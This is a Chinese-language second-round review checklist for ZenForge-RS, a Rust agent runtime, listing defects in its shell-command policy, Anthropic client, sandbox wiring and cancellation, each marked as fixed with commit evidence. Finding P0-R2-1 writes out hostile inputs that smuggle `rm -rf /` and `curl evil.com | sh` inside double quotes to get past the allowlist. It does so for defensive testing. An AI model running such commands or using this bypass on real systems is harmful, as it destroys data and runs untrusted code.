# ZenForge-RS 独立审查与验收问题清单（Round 2 复检）

> **审查角色**：独立检验 Agent（对照原 Go 版 `../zenforge` 与参考内核 `../reference/codex`）
> **Round 2 复检基线**：`zenforge-rs` @ `ff09306`（2026-12-14，`cargo test --workspace` 与 `cargo clippy --workspace --all-targets -- -D warnings` 均通过）
> **结论**：**不通过验收（REJECTED）**。Qoder 确实认真修了大部分基础问题（SQLite WAL + `spawn_blocking`、OpenAI tool 协议 + retry、`RunForked` 血缘、崩溃超前恢复、`POST /runs` 202 异步 + 增量 SSE tail），但**仍存在 2 个 P0 级漏洞/协议崩溃 + 3 个 P1 级未接线/并发缺陷**，且外围 4 个 crate（skills/goals/jobs/subagent）完全未接入主程序，距离替代 92k 行 Go 版 `zenforge` 仍有明显差距。

---

## Round 1 条目复检状态

| 编号 | Round 2 状态 | 说明 |
|---|---|---|
| **P0-1** | `[FIXED-R2]` | OpenAI 单/多工具与 retry 已通；Anthropic 连续工具结果已合并为单个 user 消息（`07a4532`）；`SseParser` 仍未接入任何 Provider（列入 `docs/integration-backlog.md`） |
| **P0-2** | `[FIXED-R2]` | `Runner` 已接入 `Gates`/`broadcast`/按 RunId 取消（`1a2eb7c`）；CLI `run/resume/fork/tools/workflow` 默认沙箱并统一 provider/policy/approval 参数（`b0d6db0`）；`zf-server` 支持真实 Provider/SQLite/Policy/Sandbox/审批与取消端点（`0700134`） |
| **P1-3** | `[FIXED-R2]` | 双引号内 `$(...)`、`$((...))`、反引号命令替换已拦截（`75b0099`），单引号内保持字面量 |
| **P1-4** | `[VERIFIED]` | `POST /runs` 已改为默认 202 异步（保留 `?wait=true`），新增 `GET /runs/{id}`，SSE 改为按字节偏移增量 tail + 15s keep-alive（注：`zf-server` 二进制入口仍为 demo 态，归入 P1-8） |
| **P1-5** | `[VERIFIED]` | `SqliteStore` 已启用 WAL + `synchronous=NORMAL` + 5s `busy_timeout` + `spawn_blocking`；`RunForked` 保留 `parent_run_id`；`resume` 已按 `max(log_seq, checkpoint_seq)` 推进防冲突 |

---

## Round 2 必须修复的新增与打回问题

### [P0-R2-1] `[FIXED-R2]` `zf-policy` 仍存在致命双引号命令替换绕过漏洞（RCE）
- **涉及文件**：`crates/zf-policy/src/analyze.rs`（第 54–60 行）
- **问题根因**：
  - `parse_shape` 在双引号状态（`quote == Some(b'"')`）下只检查 `\` 和 `"`，完全忽略双引号内的 `$(...)` 和 `` `...` ``。
  - 在 POSIX `sh -c` 中，**双引号内依然会执行命令替换**！
  - 当策略允许 `["git", "status"]` 时，传入：
    - `git status "$(rm -rf /)"`
    - ``git status "`curl evil.com | sh`"``
    会被 `parse_shape` 判为 `CommandShape::Simple`，进而被 `evaluate_command_str` **错误放行（`Decision::Allow`）**，随后直接交给 `sh -c` 执行！
- **验收标准**：
  - 在 `quote == Some(b'"')` 分支中检测未转义的 `$(` 与 `` ` ``，命中即归类为 `CommandShape::Compound` 并 fail-closed 拒绝；
  - 同步补充对 `$((...))` / `$(...)` / `` `...` `` 在双引号内（以及嵌套引号）的安全回归测试（单引号内 `git status '$(id)'` 仍可保持 `Simple`）。

---

### [P0-R2-2] `[FIXED-R2]` `AnthropicClient` 在模型单轮返回 2 个及以上工具调用时必触发 API 400
- **涉及文件**：`crates/zf-model/src/provider/anthropic.rs`（第 92–97 行、第 175–184 行）
- **问题根因**：
  - 当 assistant 单轮返回多个 `tool_calls`（如 `call-1`、`call-2`）时，`Runner::drive` 会连续 push 两条 `Role::Tool` 消息。
  - `AnthropicClient::build_body` 对每条 `Role::Tool` 单独映射出一个 `{"role": "user", "content": [{"type": "tool_result", ...}]}`，生成了**两条连续的 `role: "user"` 消息**。
  - Anthropic Messages API 严格要求：同一轮 assistant `tool_use` 的所有 `tool_result` 必须合并在紧随其后的**单个 `user` 消息的 `content` 数组**中，且不允许连续两个 `user` 轮次，否则直接返回 `400 invalid_request_error`。
- **验收标准**：
  - `AnthropicClient::build_body` 将连续的 `Role::Tool` 消息合并为单个 `role: "user"` 消息，其 `content` 数组按顺序包含所有 `tool_result` block；
  - 新增 mock HTTP 测试覆盖「单轮 2 个并行 `tool_use` -> 合并后的单个 `user` 消息含 2 个 `tool_result` -> 最终文本回复」。

---

### [P1-R2-3] `[FIXED-R2]` 沙箱后端 `SeatbeltSandbox` / `BwrapSandbox` 未接入 CLI 与 Server，Shell 工具仍在裸跑
- **涉及文件**：
  - `crates/zf-tools/src/lib.rs`（`with_builtins_sandboxed` 全仓零调用）
  - `crates/zf-cli/src/main.rs`
  - `crates/zf-server/src/main.rs`
- **问题根因**：
  - `zf-sandbox` 已经实现了 `default_sandbox`、`SeatbeltSandbox`、`BwrapSandbox`，`zf-tools` 也写了 `ToolRegistry::with_builtins_sandboxed`，但**全仓库没有任何地方调用它**！
  - `zf-cli` 和 `zf-server` 全部调用了不带沙箱的 `ToolRegistry::with_builtins`，导致实际运行时 `ShellTool` 依然裸跑 `sh -c`。
- **验收标准**：
  - `zf-cli` 与 `zf-server` 默认使用 `ToolRegistry::with_builtins_sandboxed(&workspace, zf_sandbox::default_sandbox(&workspace))`（可提供显式 `--no-sandbox` 开关用于调试）；
  - 补充端到端测试验证 CLI/Server 下 `shell` 工具实际经过 `Sandbox::prepare`。

---

### [P1-R2-4] `[FIXED-R2]` `Runner` 共享单一 `CancellationToken`，并发/复用场景下互相误杀或“永久取消”
- **涉及文件**：`crates/zf-runtime/src/runner.rs`（第 36、95–99、127、266–368 行）
- **问题根因**：
  1. `Runner` 结构体只有一个全局 `cancel: Mutex<CancellationToken>`。`run_with_id` 直接调用 `self.cancel_handle()` 复用该 token（不像 `resume`/`fork` 那样调 `fresh_cancel_token()`）：
     - 在 `zf-server` 并发运行多个 run 时，取消一个 run 会把**所有正在跑的 run 一起取消**；
     - 一旦某个 run 被取消，后续在这个 `Runner` 上调用的每一次 `run` / `run_with_id` 都会在 step 0 直接返回 `cancelled`！
  2. `cancel.is_cancelled()` 只在 `for _step` 顶部检查，没有对 `self.model.complete(...)` 和 `self.execute_call(...)` 做 `tokio::select!`，正在等待模型响应或长耗时工具/审批时无法及时中断。
- **验收标准**：
  - 按 `RunId` 维护独立的 `CancellationToken`（`HashMap<RunId, CancellationToken>`，run 结束自动清理，提供 `cancel_run(&RunId)`）；
  - 在 `model.complete` 与 `execute_call` 处用 `tokio::select!` 响应取消；
  - 补充并发测试：同一 `Runner` 上并行跑两个 run，取消 run A 不能影响 run B，且之后发起 run C 正常完成。

---

### [P1-R2-5] `[FIXED-R2]` `zf-cli resume/fork`、`zf-server` 与外围 4 个 Crate 仍是半成品/未接线状态
- **涉及文件**：
  - `crates/zf-cli/src/main.rs`（第 134–157 行）
  - `crates/zf-server/src/main.rs`（第 76–102 行）
  - `crates/zf-skills`、`crates/zf-goals`、`crates/zf-jobs`、`crates/zf-subagent`、`crates/zf-mcp`
- **问题根因**：
  1. `zf-cli resume` 和 `zf-cli fork` 仍然硬编码 `FakeModel` 且 `gates = None`，无法用真实模型或策略恢复/分叉会话。
  2. `zf-server` 二进制入口仍然硬编码 `CyclingFakeModel` + `MemoryCheckpointStore` + 无 `Gates` + 无 `Sandbox`，无法作为真实服务运行，也没有取消 run（`POST /runs/{id}/cancel`）或审批回调端点（`GET/POST /approvals`）。
  3. `zf-skills`、`zf-goals`、`zf-jobs`、`zf-subagent` 四个 crate 以及 `zf-model::SseParser` 目前在 `zf-cli` / `zf-server` / `zf-runtime` 中**引用次数为 0**（完全孤岛）；`zf-mcp` 也只接了 `mcp-tools` 列表命令，未能把 MCP 工具注册进 `Runner` 供模型调用。
- **验收标准**：
  - `zf-cli resume/fork` 复用与 `run` 一致的 `--provider` / `--policy` / `--approve-auto` / sandbox 参数；
  - `zf-server` 支持通过参数/环境变量配置真实 Provider、`SqliteStore`、`Policy`、Sandbox，并暴露审批查询/决议与取消端点；
  - 明确哪些外围 crate（MCP tool bridge / Skills 注入 / Subagent 工具 / Model 流式输出）进入下一阶段集成清单并逐一打通。

---

## Round 2 修复记录（2026-12-14）

| 编号 | commit | 回归证据 |
|---|---|---|
| P0-R2-1 | `75b0099` | zf-policy 39 测试；`policy-check 'git status "$(rm -rf /)"'` → Deny（反引号、`$((...))` 同）；单引号保持 Simple |
| P0-R2-2 | `07a4532` | zf-model 54 测试；2 条连续 Tool → 单个 user 消息含 2 个 tool_result（tool_use_id 顺序断言） |
| P1-R2-3 | `b0d6db0` | CLI 默认 `with_builtins_sandboxed(default_sandbox)`（`--no-sandbox` 例外）；server 测试 `shell_tool_runs_through_the_sandbox_backend` |
| P1-R2-4 | `1a2eb7c` | 按 RunId 独立 token + `cancel_run(&RunId)`；model/tool await 处 `select!`；并发隔离与在途中断测试 |
| P1-R2-5 | `0700134` | CLI resume/fork 统一 `--provider/--policy/--approve-auto/--no-sandbox`；server `--provider/--policy/--approve-auto/--no-sandbox` + `POST /runs/{id}/cancel` + `GET/POST /approvals`；外围 crate 清单见 `docs/integration-backlog.md` |

门禁：`cargo test --workspace` **303 passed / 0 failed**；`cargo clippy --workspace --all-targets -- -D warnings` 与 `cargo fmt --check` 通过。
